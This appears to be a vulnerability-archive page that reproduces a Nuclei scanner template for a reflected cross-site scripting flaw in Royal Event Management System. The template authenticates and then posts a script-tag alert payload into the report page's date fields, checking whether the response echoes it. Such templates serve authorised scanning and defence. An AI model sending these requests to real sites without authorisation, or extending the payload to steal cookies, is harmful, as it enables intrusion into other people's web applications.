---
title: 'royalevent-management-xss: Royal Event Management System - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Royal Event Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/royalevent/royalevent-management-xss.yaml
biupoc_url: https://poc.biu.life/ti/ApkUdjpyHjdN2HWsBo0CNVaF7rgJyIsmuhRrePiqGY7dBaAfFv3SLoRgPRC0iL81gfhRPWCZ6JG88FD40WN_MDLPg_YQRLygC5rssLNdn3uJ9V3s4QbhEis
references:
- https://app.opencve.io/cve/?vendor=event_management_system_project
- https://www.sourcecodester.com/php/15238/event-management-system-project-php-source-code.html
- https://vuldb.com/?id.195786
- https://github.com/erengozaydin/Royal-Event-Management-System-todate-SQL-Injection-Authenticated
- https://www.exploit-db.com/exploits/50934
---

# royalevent-management-xss: Royal Event Management System - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ApkUdjpyHjdN2HWsBo0CNVaF7rgJyIsmuhRrePiqGY7dBaAfFv3SLoRgPRC0iL81gfhRPWCZ6JG88FD40WN_MDLPg_YQRLygC5rssLNdn3uJ9V3s4QbhEis) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Royal Event Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Royal Event Management System contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: royalevent-management-xss

info:
  name: Royal Event Management System - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    Royal Event Management System contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.sourcecodester.com/sites/default/files/download/oretnom23/Royal%20Event.zip
    - https://packetstormsecurity.com/files/166479/Royale-Event-Management-System-1.0-Cross-Site-Scripting.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: cms,royalevent,packetstorm,xss,authenticated,intrusive,vuln

http:
  - raw:
      - |
        POST /royal_event/ HTTP/1.1
        Host: {{Hostname}}
        Content-Length: 353
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryCSxQll1eihcqgIgD

        ------WebKitFormBoundaryCSxQll1eihcqgIgD
        Content-Disposition: form-data; name="username"

        {{username}}
        ------WebKitFormBoundaryCSxQll1eihcqgIgD
        Content-Disposition: form-data; name="password"

        {{password}}
        ------WebKitFormBoundaryCSxQll1eihcqgIgD
        Content-Disposition: form-data; name="login"

        ------WebKitFormBoundaryCSxQll1eihcqgIgD--
      - |
        POST /royal_event/btndates_report.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFboH5ITu7DsGIGrD

        ------WebKitFormBoundaryFboH5ITu7DsGIGrD
        Content-Disposition: form-data; name="todate"

        2022-12-22<script>alert(document.domain)</script>
        ------WebKitFormBoundaryFboH5ITu7DsGIGrD
        Content-Disposition: form-data; name="search"

        3
        ------WebKitFormBoundaryFboH5ITu7DsGIGrD
        Content-Disposition: form-data; name="fromdate"

        2022-06-22<script>alert(document.domain)</script>
        ------WebKitFormBoundaryFboH5ITu7DsGIGrD--

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<script>alert(document.domain)</script>"
          - "Report from "
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207949b51b674090ea7f58913df9eac54594b109d66f240e3e5e320e3e27e4bbf70221009b25e243cb74288630f4c3b02c166af5ded8eed9b9dc76fe0157865a9602ddb6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_royalevent-management-xss-royal-event-management-system-cross-site-scripting.yaml`](../../pocs/2025/2025_royalevent-management-xss-royal-event-management-system-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/royalevent/royalevent-management-xss.yaml
- https://app.opencve.io/cve/?vendor=event_management_system_project
- https://www.sourcecodester.com/php/15238/event-management-system-project-php-source-code.html
- https://vuldb.com/?id.195786
- https://github.com/erengozaydin/Royal-Event-Management-System-todate-SQL-Injection-Authenticated
- https://www.exploit-db.com/exploits/50934
